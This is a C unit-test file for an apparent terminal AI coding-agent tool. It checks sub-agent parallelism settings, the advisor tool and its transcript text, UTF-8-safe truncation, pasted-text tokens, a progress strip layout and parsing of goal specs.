    CHECK(diff_changed_lines("--- a/x\n+++ b/x\n@@ -1 +1 @@\n-old\n+new\n") == 2);   /* the headers are not counted */
    CHECK(diff_changed_lines("--- a/x\n+++ b/x\n@@ -1,3 +1,3 @@\n-a\n-b\n+c\n d\n\\ No newline\n") == 3);
    CHECK(diff_changed_lines("+one\n+two") == 2 && diff_changed_lines(NULL) == 0 && diff_changed_lines("") == 0);
    for (int i = 1; i < GUIDANCE_COUNT; i++) CHECK(ADVISOR_GUIDANCE[i].uses > ADVISOR_GUIDANCE[i - 1].uses && ADVISOR_GUIDANCE[i].words > ADVISOR_GUIDANCE[i - 1].words);
    g_cfg.advisor_guidance = old_guid;

    {   /* the task tool's description tells the model about parallel sub-agents only while /effort parallel is on */
        bool old_par = g_cfg.parallel_tasks;
        g_cfg.parallel_tasks = false;
        cJSON *d = tools_definitions(); char *j = cJSON_PrintUnformatted(d);
        CHECK(strstr(j, "\"name\":\"task\"") && !strstr(j, "Parallel sub-agents are on")); free(j); cJSON_Delete(d);
        g_cfg.parallel_tasks = true;
        d = tools_definitions(); j = cJSON_PrintUnformatted(d);
        CHECK(strstr(j, "Parallel sub-agents are on") && strstr(j, "in ONE reply")); free(j); cJSON_Delete(d);
        /* automatic: the description says up to 8, split by complexity; a fixed number says that number */
        int old_n = g_cfg.parallel_n;
        g_cfg.parallel_n = 0;
        d = tools_definitions(); j = cJSON_PrintUnformatted(d);
        CHECK(strstr(j, "Up to 8 run at once") && strstr(j, "2 to 8 sub-agents depending on how complex")); free(j); cJSON_Delete(d);
        g_cfg.parallel_n = 5;
        d = tools_definitions(); j = cJSON_PrintUnformatted(d);
        CHECK(strstr(j, "Up to 5 run at once") && !strstr(j, "depending on how complex")); free(j); cJSON_Delete(d);
        g_cfg.parallel_n = old_n;
        g_cfg.parallel_tasks = old_par;
    }

    {   /* how many sub-agents run at once, and the words after /effort parallel */
        CHECK(parallel_slots(0, 2) == 2 && parallel_slots(0, 3) == 3 && parallel_slots(0, 8) == 8 && parallel_slots(0, 12) == 8 && parallel_slots(0, 1) == 2);   /* automatic: the reply's size, 2 to 8 */
        CHECK(parallel_slots(5, 2) == 5 && parallel_slots(1, 9) == 1 && parallel_slots(99, 9) == ORCH_PARALLEL_MAX);   /* a fixed number is that number */
        bool on; int n;
        CHECK(parallel_parse("on", &on, &n) == 0 && on && n == -1);
        CHECK(parallel_parse("off", &on, &n) == 0 && !on);
        CHECK(parallel_parse("auto", &on, &n) == 0 && on && n == 0);
        CHECK(parallel_parse("6", &on, &n) == 0 && on && n == 6);
        CHECK(parallel_parse("on 4", &on, &n) == 0 && on && n == 4);
        CHECK(parallel_parse("on auto", &on, &n) == 0 && on && n == 0);
        CHECK(parallel_parse("  on  12 ", &on, &n) == 0 && n == 12);
        CHECK(parallel_parse("0", &on, &n) < 0 && parallel_parse("21", &on, &n) < 0 && parallel_parse("-2", &on, &n) < 0);
        CHECK(parallel_parse("maybe", &on, &n) < 0 && parallel_parse("off 3", &on, &n) < 0 && parallel_parse("on 3 4", &on, &n) < 0 && parallel_parse("3x", &on, &n) < 0 && parallel_parse("", &on, &n) < 0);
        /* a task's isolation: its argument or its agent file's key; worktree from either, none/empty is none, anything else is an error */
        CHECK(task_isolation(NULL, NULL) == 0 && task_isolation("", "") == 0 && task_isolation("none", NULL) == 0 && task_isolation(NULL, "NONE") == 0);
        CHECK(task_isolation("worktree", NULL) == 1 && task_isolation(NULL, "worktree") == 1 && task_isolation("WorkTree", "") == 1 && task_isolation("worktree", "worktree") == 1);
        CHECK(task_isolation("none", "worktree") == 1 && task_isolation("worktree", "none") == 1);   /* either one asks for a copy */
        CHECK(task_isolation("copy", NULL) == -1 && task_isolation(NULL, "git") == -1 && task_isolation("worktree", "bogus") == -1 && task_isolation("bogus", "worktree") == -1);
        CHECK(task_isolation("worktree ", NULL) == -1 && task_isolation("work", NULL) == -1);
        /* a session that fixed the number is merged with one that turned parallel on: both survive */
        char *m = config_merge("a=1\n", "a=1\nparallel_agents=6\n", "a=1\nparallel=on\n");
        CHECK(strstr(m, "parallel_agents=6\n") && strstr(m, "parallel=on\n")); free(m);
    }

    /* the tool is on offer only while an advisor is set, and says so when called without one */
    char *old_adv = g_cfg.advisor;
    g_cfg.advisor = NULL;
    cJSON *defs = tools_definitions(); char *t = cJSON_PrintUnformatted(defs);
    CHECK(!strstr(t, "\"advisor\"") && !strstr(tools_summary_line(), "advisor")); free(t); cJSON_Delete(defs);
    sbuf out; sb_init(&out);
    CHECK(tools_execute("advisor", NULL, &out) == TOOL_ERROR && strstr(out.data, "no advisor is set")); sb_free(&out);
    g_cfg.advisor = "big:70b";
    defs = tools_definitions(); t = cJSON_PrintUnformatted(defs);
    CHECK(strstr(t, "\"name\":\"advisor\"") && strstr(tools_summary_line(), "task, advisor")); free(t);
    cJSON *last = cJSON_GetArrayItem(defs, cJSON_GetArraySize(defs) - 1);
    CHECK_STR(cJSON_GetObjectItem(cJSON_GetObjectItem(last, "function"), "name")->valuestring, "advisor");   /* last: the tools before it keep their place in the prompt */
    t = cJSON_PrintUnformatted(last); CHECK(strstr(t, "\"required\":[]") != NULL); free(t);             /* the question is optional */
    cJSON_Delete(defs);
    sb_init(&out); CHECK(tools_execute("advisor", NULL, &out) == TOOL_ERROR && strstr(out.data, "no advisor is set")); sb_free(&out);   /* set, but nothing to run it (main.c's hook) */
    g_cfg.advisor = old_adv;
}

/* strict enough to see a sequence cut at either end: every lead byte has its continuation bytes, and none stand alone */
static bool utf8_valid(const char *s) {
    for (const unsigned char *p = (const unsigned char *)s; *p; ) {
        int n = *p < 0x80 ? 0 : (*p & 0xE0) == 0xC0 ? 1 : (*p & 0xF0) == 0xE0 ? 2 : (*p & 0xF8) == 0xF0 ? 3 : -1;
        if (n < 0) return false;
        p++;
        for (; n > 0; n--, p++) if ((*p & 0xC0) != 0x80) return false;
    }
    return true;
}

/* ---------- the conversation as quoted text (what the advisor is shown) ---------- */
static cJSON *tmsg(const char *role, const char *content) {
    cJSON *m = cJSON_CreateObject();
    cJSON_AddStringToObject(m, "role", role); cJSON_AddStringToObject(m, "content", content);
    return m;
}
static void test_transcript(void) {
    cJSON *msgs = cJSON_CreateArray();
    cJSON_AddItemToArray(msgs, tmsg("user", "old request"));
    cJSON_AddItemToArray(msgs, tmsg("assistant", "old answer"));
    cJSON_AddItemToArray(msgs, tmsg("user", "fix the parser"));                 /* [2] the request being worked on */
    cJSON *a = tmsg("assistant", "Let me look.");
    cJSON *calls = cJSON_AddArrayToObject(a, "tool_calls");
    cJSON *call = cJSON_CreateObject(); cJSON *fn = cJSON_AddObjectToObject(call, "function");
    cJSON_AddStringToObject(fn, "name", "read_file");
    cJSON_AddStringToObject(cJSON_AddObjectToObject(fn, "arguments"), "path", "src/parser.py");
    cJSON_AddItemToArray(calls, call);
    cJSON_AddItemToArray(msgs, a);
    cJSON *t = tmsg("tool", "def parse(): pass\n"); cJSON_AddStringToObject(t, "tool_name", "read_file");
    cJSON_AddItemToArray(msgs, t);
    cJSON *ask = tmsg("assistant", "");                                          /* the turn that calls the advisor */
    calls = cJSON_AddArrayToObject(ask, "tool_calls");
    call = cJSON_CreateObject(); fn = cJSON_AddObjectToObject(call, "function");
    cJSON_AddStringToObject(fn, "name", "advisor");
    cJSON_AddStringToObject(cJSON_AddObjectToObject(fn, "arguments"), "question", "SECRET_QUESTION");
    cJSON_AddItemToArray(calls, call);
    cJSON_AddItemToArray(msgs, ask);

    char *x = transcript_text(msgs, 2, 100000);
    CHECK(strstr(x, "[user]\nold request\n\n[agent]\nold answer\n\n[user]\nfix the parser\n\n") == x);
    CHECK(strstr(x, "[agent]\nLet me look.\n→ read_file({\"path\":\"src/parser.py\"})\n\n") != NULL);
    CHECK(strstr(x, "[result of read_file]\ndef parse(): pass\n\n") != NULL);
    CHECK(!strstr(x, "SECRET_QUESTION") && !strstr(x, "advisor"));   /* the question travels separately; an empty turn is no block */
    free(x);

    /* too small for everything: the newest blocks win, the request stays, and the gap is named */
    x = transcript_text(msgs, 2, 140);
    CHECK(strstr(x, "fix the parser") != NULL && strstr(x, "def parse()") != NULL);
    CHECK(!strstr(x, "old request") && !strstr(x, "old answer"));
    CHECK(strstr(x, "[… 2 earlier messages left out to fit …]\n\n[user]\nfix the parser") == x);
    free(x);
    x = transcript_text(msgs, -1, 110);   /* nothing pinned: just the tail */
    CHECK(!strstr(x, "fix the parser") && strstr(x, "def parse()") != NULL);
    free(x);

    /* a long result loses its middle, on UTF-8 boundaries, and says how much */
    sbuf big; sb_init(&big);
    sb_puts(&big, "HEAD-OF-FILE\n"); for (int i = 0; i < 2000; i++) sb_puts(&big, "æøå "); sb_puts(&big, "\nTAIL-OF-FILE");
    cJSON *bt = tmsg("tool", big.data); cJSON_AddStringToObject(bt, "tool_name", "bash");
    cJSON_AddItemToArray(msgs, bt);
    x = transcript_text(msgs, 2, 100000);
    CHECK(strstr(x, "HEAD-OF-FILE") && strstr(x, "TAIL-OF-FILE") && strstr(x, " bytes cut …]"));
    CHECK(strlen(x) < 5000);
    CHECK(utf8_valid(x));
    free(x); sb_free(&big);
    /* the cut points have to land inside a character some of the time: shift the text a byte at a time */
    for (int shift = 0; shift < 7; shift++) {
        sbuf t; sb_init(&t);
        for (int i = 0; i < shift; i++) sb_putc(&t, 'x');
        for (int i = 0; i < 800; i++) sb_puts(&t, "æøå€");   /* 2+2+2+3 bytes */
        sbuf o; sb_init(&o); sb_put_cut(&o, t.data, 1000);
        CHECK(utf8_valid(o.data) && o.len < 1100 && strstr(o.data, "bytes cut"));
        sb_free(&o); sb_free(&t);
    }

    cJSON *none = cJSON_CreateArray();
    x = transcript_text(none, -1, 1000); CHECK_STR(x, ""); free(x);
    cJSON_Delete(none); cJSON_Delete(msgs);
}

/* ---------- hosted APIs for the advisor: what goes out, what comes back ---------- */
static cJSON *jget(cJSON *o, const char *path) {   /* "a.b.0.c" */
    char buf[256]; snprintf(buf, sizeof buf, "%s", path);
    for (char *k = strtok(buf, "."); k && o; k = strtok(NULL, ".")) o = (*k >= '0' && *k <= '9') ? cJSON_GetArrayItem(o, atoi(k)) : cJSON_GetObjectItemCaseSensitive(o, k);
    return o;
}
static const char *jstr_at(cJSON *o, const char *path) { cJSON *v = jget(o, path); return cJSON_IsString(v) ? v->valuestring : NULL; }

/* a sub-agent's log: appended in order, and past the cap the front goes, whole lines only */
static void test_agent_log(void) {
    sbuf b; sb_init(&b);
    agent_log_add(&b, "one\n", 100); agent_log_add(&b, "two\n", 100);
    CHECK(!strcmp(b.data, "one\ntwo\n"));
    sb_free(&b); sb_init(&b);
    for (int i = 0; i < 50; i++) { char l[32]; snprintf(l, sizeof l, "line %02d\n", i); agent_log_add(&b, l, 120); }
    CHECK(b.len <= 120);
    CHECK(!strncmp(b.data, "… earlier lines dropped\n", 25));
    CHECK(strstr(b.data, "line 49\n") != NULL && strstr(b.data, "line 00") == NULL);
    CHECK(b.data[b.len - 1] == '\n');
    const char *p = strchr(b.data, '\n') + 1;                     /* after the note: a whole line starts */
    CHECK(!strncmp(p, "line ", 5));
    sb_free(&b);
    /* what a tool prints is plain text in the log: colour codes and carriage returns go */
    sb_init(&b);
    agent_log_add(&b, "\x1b[31mred\x1b[0m ok\r\n\tdone\x1b", 100);
    CHECK(!strcmp(b.data, "red ok\n\tdone"));
    sb_free(&b);
}

/* the running-tasks strip: how many rows fit, and one row fitted to the width */
static int u8cols(const char *s) {   /* columns: a character is one, an SGR escape none */
    int w = 0;
    for (const unsigned char *p = (const unsigned char *)(s ? s : ""); *p; p++) {
        if (p[0] == 27 && p[1] == '[') { while (*p && *p != 'm') p++; if (!*p) break; continue; }
        if ((*p & 0xC0) != 0x80) w++;
    }
    return w;
}
static int glyph_n(const char *s, const char *g) {
    int n = 0; size_t gl = strlen(g);
    for (const char *p = s; p && (p = strstr(p, g)); p += gl) n++;
    return n;
}
static bool ends_with(const char *s, const char *suf) {
    size_t n = s ? strlen(s) : 0, m = suf ? strlen(suf) : 0;
    return n >= m && !memcmp(s + n - m, suf, m);
}
static void lay_check(int room, int total, int rows, int shown, bool main_row, bool more) {
    int r = -1, s = -1; bool m = !main_row, o = !more;
    strip_layout(room, total, &r, &s, &m, &o);
    CHECK(r == rows && s == shown && m == main_row && o == more);
}
static void test_strip(void) {
    lay_check(10, 0, 0, 0, false, false);   /* nothing running */
    lay_check(10, 2, 3, 2, true, false);    /* ● main and both tasks */
    lay_check(2, 2, 2, 2, false, false);    /* the tasks fill the room: no main row */
    lay_check(4, 6, 4, 2, true, true);      /* main, two tasks, then "show all" */
    lay_check(1, 6, 1, 0, false, true);     /* only "show all" */
    lay_check(2, 6, 2, 1, false, true);     /* one task, then "show all" */
    lay_check(4, 3, 4, 3, true, false);     /* main and every task */
    lay_check(4, 4, 4, 4, false, false);    /* four tasks, no room for main */
    lay_check(0, 6, 0, 0, false, false);
    lay_check(-3, 6, 0, 0, false, false);
    lay_check(5, -1, 0, 0, false, false);
    strip_layout(4, 6, NULL, NULL, NULL, NULL);   /* the outs are optional */
    CHECK(true);

    char out[512];
    const char *right = "12s · ↓ 0";
    strip_row(out, sizeof out, 60, STRIP_ROW_TASK, "general", 16, "find the needle", 0, 0, right);
    CHECK(u8cols(out) == 60);
    CHECK(!strncmp(out, "  ◯ general", 11));
    CHECK(strstr(out, "find the needle") != NULL);
    CHECK(ends_with(out, right));
    CHECK(utf8_ok(out, strlen(out)));

    strip_row(out, sizeof out, 40, STRIP_ROW_TASK, "general", 16,
              "find the needle in the haystack", 0, 0, "9s · ↓ 1");
    CHECK(u8cols(out) == 40);
    CHECK(strstr(out, "…") != NULL);
    CHECK(ends_with(out, "9s · ↓ 1"));

    strip_row(out, sizeof out, 80, STRIP_ROW_TASK, "lean-tracks-economy", 19, NULL, 9, 10, "1s · ↓ 1");
    CHECK(u8cols(out) == 80 && ends_with(out, "1s · ↓ 1"));   /* the time and tokens at the right edge, as on an activity row */
    CHECK(glyph_n(out, "▰") == 18 && glyph_n(out, "▱") == 2);
    CHECK(strstr(out, "▱  9/10 ") != NULL);                  /* the fraction right after the bar */
    CHECK(strchr(out, 27) == NULL);                           /* no colour unless asked for */

    strip_row(out, sizeof out, 80, STRIP_ROW_TASK, "lean-tracks-economy", 19, NULL, 10, 10, "1s · ↓ 1");
    CHECK(glyph_n(out, "▰") == 20 && glyph_n(out, "▱") == 0);
    strip_row(out, sizeof out, 80, STRIP_ROW_TASK, "lean-tracks-economy", 19, NULL, 0, 10, "1s · ↓ 1");
    CHECK(glyph_n(out, "▰") == 0 && glyph_n(out, "▱") == 20);
    strip_row(out, sizeof out, 80, STRIP_ROW_TASK, "lean-tracks-economy", 19, NULL, 26, 29, "1s · ↓ 1");
    CHECK(glyph_n(out, "▰") == 17 && glyph_n(out, "▱") == 3);
    strip_row(out, sizeof out, 80, STRIP_ROW_MAIN, "main", 4, NULL, 4, 10, NULL);
    CHECK(glyph_n(out, "▰") == 8 && glyph_n(out, "▱") == 12 && strstr(out, "4/10") != NULL);
    strip_row(out, sizeof out, 80, STRIP_ROW_MAIN, "main", 4, NULL, 1, 100, NULL);
    CHECK(glyph_n(out, "▰") == 1);   /* a start that would round to an empty bar still fills one cell */

    /* a sub-agent's rounds: the bar and the fraction coloured, ended with 39 (a reset would clear a selected row's band) */
    strip_row_c(out, sizeof out, 80, STRIP_ROW_TASK, "iso-waiter", 10, NULL, 3, 25, "1m 53s · ↓ 223 tokens", C_CYAN);
    CHECK(u8cols(out) == 80 && ends_with(out, "1m 53s · ↓ 223 tokens"));
    CHECK(!strncmp(out, "  ◯ iso-waiter  " C_CYAN "▰▰", strlen("  ◯ iso-waiter  " C_CYAN "▰▰")));
    CHECK(glyph_n(out, "▰") == 2 && glyph_n(out, "▱") == 18 && strstr(out, "  3/25\x1b[39m ") != NULL);
    CHECK(strstr(out, "\x1b[0m") == NULL && strstr(out, "\x1b[m") == NULL);
    strip_row_c(out, sizeof out, 44, STRIP_ROW_TASK, "iso-waiter", 10, NULL, 3, 25, "1m 53s · ↓ 223 tokens", C_CYAN);
    CHECK(u8cols(out) == 44 && glyph_n(out, "▰") == 0 && strstr(out, "3/25") != NULL && ends_with(out, "223 tokens"));   /* narrow: the bar goes first */
    strip_row_c(out, sizeof out, 30, STRIP_ROW_TASK, "iso-waiter", 10, NULL, 3, 25, "1m 53s · ↓ 223 tokens", C_CYAN);
    CHECK(u8cols(out) <= 30 && strstr(out, "3/25") != NULL && strstr(out, "tokens") == NULL);   /* narrower: the time goes, the fraction stays */
    CHECK(strstr(out, "\x1b[39m") != NULL && utf8_ok(out, strlen(out)));
    strip_row_c(out, sizeof out, 18, STRIP_ROW_TASK, "iso-waiter", 10, NULL, 3, 25, "1m 53s", C_CYAN);
    CHECK(u8cols(out) <= 18 && utf8_ok(out, strlen(out)));   /* cut, the escapes counted as no column */

    strip_row(out, sizeof out, 12, STRIP_ROW_MAIN, "main", 4, NULL, 4, 10, NULL);
    CHECK(glyph_n(out, "▰") == 0 && glyph_n(out, "▱") == 0);   /* no room for four cells: the bar is dropped */
    CHECK(strstr(out, "4/10") != NULL && u8cols(out) <= 12);

    strip_row(out, sizeof out, 40, STRIP_ROW_ALL, "show all · 8 running", 0, NULL, 0, 0, NULL);
    CHECK_STR(out, "  show all · 8 running");
    CHECK(u8cols(out) <= 40);

    strip_row(out, sizeof out, 40, STRIP_ROW_MAIN, "main", 10, NULL, 0, 0, NULL);
    CHECK_STR(out, "● main");

    strip_row(out, sizeof out, 5, STRIP_ROW_TASK, "lean-tracks-economy", 19,
              "doing a long thing", 0, 0, "9s · ↓ 1");
    CHECK(u8cols(out) <= 5 && utf8_ok(out, strlen(out)));

    strip_row(out, sizeof out, 40, STRIP_ROW_TASK, NULL, 0, NULL, 0, 0, NULL);
    CHECK(u8cols(out) <= 40 && utf8_ok(out, strlen(out)));
    strip_row(NULL, 0, 80, STRIP_ROW_TASK, "a", 4, "b", 1, 2, "c");
    char tiny[1] = { 'x' };
    strip_row(tiny, 1, 80, STRIP_ROW_MAIN, "main", 4, "hi", 1, 2, "x");
    CHECK(tiny[0] == 0);
}

/* a pasted block in the prompt is a token; the text goes back in on submit, whole tokens only */
static void test_paste(void) {
    const char *in = "look [Pasted text #1 +3 lines] and [Pasted text #2 +2 lines]!";
    size_t sp[4][2]; int ks[4], ns[4];
    size_t n = paste_tokens(in, strlen(in), sp, ks, ns, 4);
    CHECK(n == 2);
    CHECK(n == 2 && sp[0][0] == 5 && sp[0][1] == 30 && ks[0] == 1 && ns[0] == 3);
    CHECK(n == 2 && ks[1] == 2 && ns[1] == 2);
    CHECK(paste_tokens("[Pasted text #1 +3 lines", 24, NULL, NULL, NULL, 4) == 0);   /* not finished */
    CHECK(paste_tokens("[Pasted text #0 +3 lines]", 25, NULL, NULL, NULL, 4) == 0);  /* no paste 0 */
    const char *texts[2] = { "a\nb\nc", "d\ne" }; int lines[2] = { 3, 2 };
    char *o = paste_expand(in, strlen(in), texts, lines, 2);
    CHECK(!strcmp(o, "look a\nb\nc and d\ne!"));
    free(o);
    o = paste_expand("[Pasted text #1 +4 lines] x", 27, texts, lines, 2);   /* a token whose count was edited: literal */
    CHECK(!strcmp(o, "[Pasted text #1 +4 lines] x"));
    free(o);
    o = paste_expand("[Pasted text #9 +3 lines]", 25, texts, lines, 2);      /* a number with no paste: literal */
    CHECK(!strcmp(o, "[Pasted text #9 +3 lines]"));
    free(o);
    const char *ten = "[Pasted text #1 +3 lines]";                       /* a token that ends the input */
    o = paste_expand(ten, strlen(ten), texts, lines, 2);
    CHECK(!strcmp(o, "a\nb\nc"));
    free(o);
    CHECK(paste_tokens(ten, strlen(ten), NULL, NULL, NULL, 4) == 1);
    o = paste_expand("", 0, texts, lines, 2);
    CHECK(o && !*o);
    free(o);
}

/* pasted text: what makes a block, how a bracketed paste becomes text, and the token edge cases */
static void test_paste_more(void) {
    int lines = -1;
    /* a block is more than 3 lines or more than 800 bytes; each newline counts, and a last line without one too */
    CHECK(!paste_is_block("a\nb\nc", 5, &lines) && lines == 3);
    CHECK(!paste_is_block("a\nb\nc\n", 6, &lines) && lines == 3);
    CHECK(paste_is_block("a\nb\nc\nd", 7, &lines) && lines == 4);
    CHECK(paste_is_block("a\nb\nc\nd\n", 8, &lines) && lines == 4);
    CHECK(!paste_is_block("", 0, &lines) && lines == 0);
    CHECK(!paste_is_block("x", 1, NULL));                                  /* lines may be NULL */
    char *b801 = malloc(801); memset(b801, 'x', 801);
    CHECK(!paste_is_block(b801, 800, &lines) && lines == 1);             /* 800 bytes, one line: typed in */
    CHECK(paste_is_block(b801, 801, &lines) && lines == 1);              /* 801 bytes: a block */
    free(b801);
    /* the limit is in bytes: 266 three-byte characters are 798 bytes (typed in), 267 are 801 (a block) */
    { size_t n = 267 * 3; char *u = malloc(n);
      for (size_t i = 0; i < 267; i++) memcpy(u + 3 * i, "\xe6\x97\xa5", 3);   /* 日 */
      CHECK(paste_is_block(u, n, NULL));
      CHECK(!paste_is_block(u, 266 * 3, NULL));
      free(u); }

    /* a bracketed paste as text: CRLF and CR are line breaks; tab stays; controls, DEL and NUL go */
    size_t n = 0; char *t;
    t = paste_clean("a\r\nb", 4, &n); CHECK(!strcmp(t, "a\nb") && n == 3); free(t);
    t = paste_clean("a\rb", 3, &n); CHECK(!strcmp(t, "a\nb") && n == 3); free(t);
    t = paste_clean("a\r\r\nb", 5, &n); CHECK(!strcmp(t, "a\n\nb") && n == 4); free(t);   /* CR, then CRLF */
    t = paste_clean("a\r", 2, &n); CHECK(!strcmp(t, "a\n") && n == 2); free(t);           /* a trailing CR */
    t = paste_clean("a\tb", 3, &n); CHECK(!strcmp(t, "a\tb") && n == 3); free(t);         /* tab stays */
    t = paste_clean("a\x1b[Db", 5, &n); CHECK(!strcmp(t, "a[Db") && n == 4); free(t);     /* ESC goes, the rest is text */
    t = paste_clean("a\x7f" "b", 3, &n); CHECK(!strcmp(t, "ab") && n == 2); free(t);      /* DEL is not a backspace in text */
    t = paste_clean("a\0b", 3, &n); CHECK(!strcmp(t, "ab") && n == 2); free(t);           /* NUL goes */
    t = paste_clean("a\x07\x08\x0b" "b", 5, &n); CHECK(!strcmp(t, "ab") && n == 2); free(t);   /* BEL, BS, VT */
    t = paste_clean("", 0, &n); CHECK(t && !*t && n == 0); free(t);
    t = paste_clean("\n\n", 2, &n); CHECK(!strcmp(t, "\n\n") && n == 2); free(t);         /* newlines stay */
    t = paste_clean("日本 🙂 é", strlen("日本 🙂 é"), &n); CHECK(!strcmp(t, "日本 🙂 é")); free(t);   /* UTF-8 is text */
    t = paste_clean("x", 1, NULL); CHECK(!strcmp(t, "x")); free(t);                      /* out_len may be NULL */
    t = paste_clean("a\xff" "b", 3, &n); CHECK(!strcmp(t, "a\xef\xbf\xbd" "b") && n == 5); free(t);   /* a bad byte: U+FFFD */
    t = paste_clean("a\xe5" "x", 3, &n); CHECK(!strcmp(t, "a\xef\xbf\xbdx") && n == 5); free(t);   /* a Latin-1 å alone */
    t = paste_clean("\xe6\x97" "x", 3, &n); CHECK(!strcmp(t, "\xef\xbf\xbd\xef\xbf\xbd" "x") && n == 7); free(t);   /* a cut character: one U+FFFD per byte */
    { size_t big = 1u << 20; char *in = malloc(big); memset(in, 'q', big);
      t = paste_clean(in, big, &n); CHECK(n == big && t[big - 1] == 'q'); free(t); free(in); }

    /* the tokens, at their edges (every literal is measured with strlen, so no length can be miscounted) */
    const char *texts[2] = { "a\nb\nc", "d\ne" }; const int tl[2] = { 3, 2 };
    const char *s1;
    char *o;
    s1 = "[Pasted text #99999999999 +3 lines]";                       /* K with too many digits: literal */
    o = paste_expand(s1, strlen(s1), texts, tl, 2); CHECK(!strcmp(o, s1)); free(o);
    s1 = "[Pasted text #1 +99999999999 lines]";                       /* N with too many digits: literal */
    o = paste_expand(s1, strlen(s1), texts, tl, 2); CHECK(!strcmp(o, s1)); free(o);
    s1 = "[Pasted text #1 +3 lines]";                                 /* no pastes at all: literal */
    o = paste_expand(s1, strlen(s1), texts, tl, 0); CHECK(!strcmp(o, s1)); free(o);
    s1 = "[Pasted text #1 +3 lines][Pasted text #2 +2 lines]";       /* two in a row */
    o = paste_expand(s1, strlen(s1), texts, tl, 2); CHECK(!strcmp(o, "a\nb\nc" "d\ne")); free(o);
    s1 = "[Pasted text #1 +3 lines] [Pasted text #1 +3 lines]";      /* the same K twice */
    o = paste_expand(s1, strlen(s1), texts, tl, 2); CHECK(!strcmp(o, "a\nb\nc a\nb\nc")); free(o);
    s1 = "日[Pasted text #1 +3 lines]🙂";                              /* UTF-8 around a token */
    o = paste_expand(s1, strlen(s1), texts, tl, 2); CHECK(!strcmp(o, "日a\nb\nc🙂")); free(o);
    /* text that looks like a token is pasted text: it is not expanded again */
    const char *tricky[1] = { "see [Pasted text #1 +3 lines] here" }; const int t1[1] = { 3 };
    s1 = "[Pasted text #1 +3 lines]";
    o = paste_expand(s1, strlen(s1), tricky, t1, 1);
    CHECK(!strcmp(o, "see [Pasted text #1 +3 lines] here")); free(o);
    /* a long paste expands to its full length */
    { size_t L = 200000; char *big = malloc(L + 1); memset(big, 'z', L); big[L] = 0;
      const char *bt[1] = { big }; const int bl[1] = { 100000 };
      s1 = "[Pasted text #1 +100000 lines]";
      o = paste_expand(s1, strlen(s1), bt, bl, 1);
      CHECK(strlen(o) == L); free(o); free(big); }
    /* twenty tokens: the scan stops at the array's size */
    { char many[32 * 30]; size_t m = 0;
      for (int i = 1; i <= 20; i++) m += (size_t)sprintf(many + m, "[Pasted text #%d +4 lines] ", i);
      size_t sp[16][2]; int ks[16], ns[16];
      CHECK(paste_tokens(many, m, sp, ks, ns, 16) == 16);
      CHECK(paste_tokens(many, m, NULL, NULL, NULL, 40) == 20); }
    /* the notcurses field's paste store (term.c, shared with the ANSI editor): a block is a token, the sent text has
     * its tokens put back, and the prompt's pastes are forgotten at the submit */
    char tok[64];
    CHECK(term_paste_token("a\nb\nc\nd\ne", 9, tok, sizeof tok) && !strcmp(tok, "[Pasted text #1 +5 lines]"));
    CHECK(!term_paste_token("a\nb\nc", 5, tok, sizeof tok));              /* three lines: typed in, no token */
    char *sent = term_paste_expand("x [Pasted text #1 +5 lines] y", strlen("x [Pasted text #1 +5 lines] y"));
    CHECK(sent && !strcmp(sent, "x a\nb\nc\nd\ne y")); free(sent);
    sent = term_paste_expand("[Pasted text #1 +5 lines]", strlen("[Pasted text #1 +5 lines]"));   /* forgotten: literal now */
    CHECK(sent && !strcmp(sent, "[Pasted text #1 +5 lines]")); free(sent);
    CHECK(term_paste_token("t\tu\n1\n2\n3", strlen("t\tu\n1\n2\n3"), tok, sizeof tok) && !strcmp(tok, "[Pasted text #1 +4 lines]"));
    { int tl = -1; const char *pt = term_paste_text(1, &tl);   /* the paste's text and line count, for Ctrl-O and the view */
      CHECK(pt && !strcmp(pt, "t\tu\n1\n2\n3") && tl == 4);
      CHECK(term_paste_text(2, NULL) == NULL && term_paste_text(0, NULL) == NULL); }
    term_paste_reset();
    sent = term_paste_expand("[Pasted text #1 +4 lines]", 25); CHECK(sent && !strcmp(sent, "[Pasted text #1 +4 lines]")); free(sent);
    /* the rows the paste viewer shows (both screens): cut at the width, one column per code point, empty lines kept */
    { size_t n = 0; size_t (*r)[2];
      r = paste_rows("abcdef", 4, &n); CHECK(n == 2 && r[0][0] == 0 && r[0][1] == 4 && r[1][0] == 4 && r[1][1] == 2); free(r);
      r = paste_rows("ab\n\ncd", 10, &n); CHECK(n == 3 && r[1][1] == 0 && r[2][0] == 4 && r[2][1] == 2); free(r);   /* an empty line is a row */
      r = paste_rows("ab\n", 10, &n); CHECK(n == 2 && r[1][1] == 0); free(r);                                    /* a trailing newline: an empty last row */
      r = paste_rows("", 10, &n); CHECK(n == 1 && r[0][1] == 0); free(r);
      r = paste_rows("日本語", 2, &n); CHECK(n == 2 && r[0][1] == 6 && r[1][1] == 3); free(r);                    /* two code points a row, the bytes kept whole */
      r = paste_rows("🙂🙂🙂", 1, &n); CHECK(n == 3 && r[1][0] == 4 && r[2][1] == 4); free(r);                    /* a 4-byte character is one column */
      r = paste_rows("abc", 0, &n); CHECK(n == 3); free(r);                                                       /* width below 1 is 1 */
      char *big = malloc(5001); memset(big, 'x', 5000); big[5000] = 0;
      r = paste_rows(big, 80, &n); CHECK(n == 63 && r[62][0] + r[62][1] == 5000); free(r); free(big); }
    /* a token that is the whole input, and one with text after it */
    s1 = "[Pasted text #1 +3 lines]";
    CHECK(paste_tokens(s1, strlen(s1), NULL, NULL, NULL, 4) == 1);
    s1 = "[Pasted text #1 +3 lines]x";
    CHECK(paste_tokens(s1, strlen(s1), NULL, NULL, NULL, 4) == 1);
}

static void test_goal(void) {
    char err[160], why[200];
    goal_spec g;
    CHECK(goal_parse("\"./bench.sh\" ", &g, err, sizeof err) == false);   /* no goal after the metric */
    CHECK(strstr(err, "no goal") != NULL);
    CHECK(goal_parse("\"./bench.sh --fast\" min -n 2 -k 4 make it run in 10 ms", &g, err, sizeof err));
    CHECK_STR(g.metric, "./bench.sh --fast"); CHECK(g.lower && g.rounds == 2 && g.cands == 4); CHECK_STR(g.task, "make it run in 10 ms");
    goal_spec_free(&g);
    CHECK(goal_parse("\"cat score\" -k 3 -n 5 max faster", &g, err, sizeof err));   /* options in any order, after the metric */
    CHECK_STR(g.metric, "cat score"); CHECK(!g.lower && g.rounds == 5 && g.cands == 3); CHECK_STR(g.task, "faster");
    goal_spec_free(&g);
    CHECK(goal_parse("'wc -l x' do it", &g, err, sizeof err));   /* defaults: 3 rounds, 3 candidates, higher is better */
    CHECK(g.rounds == 3 && g.cands == ORCH_WORKERS_DEFAULT && !g.lower); CHECK_STR(g.task, "do it");
    goal_spec_free(&g);
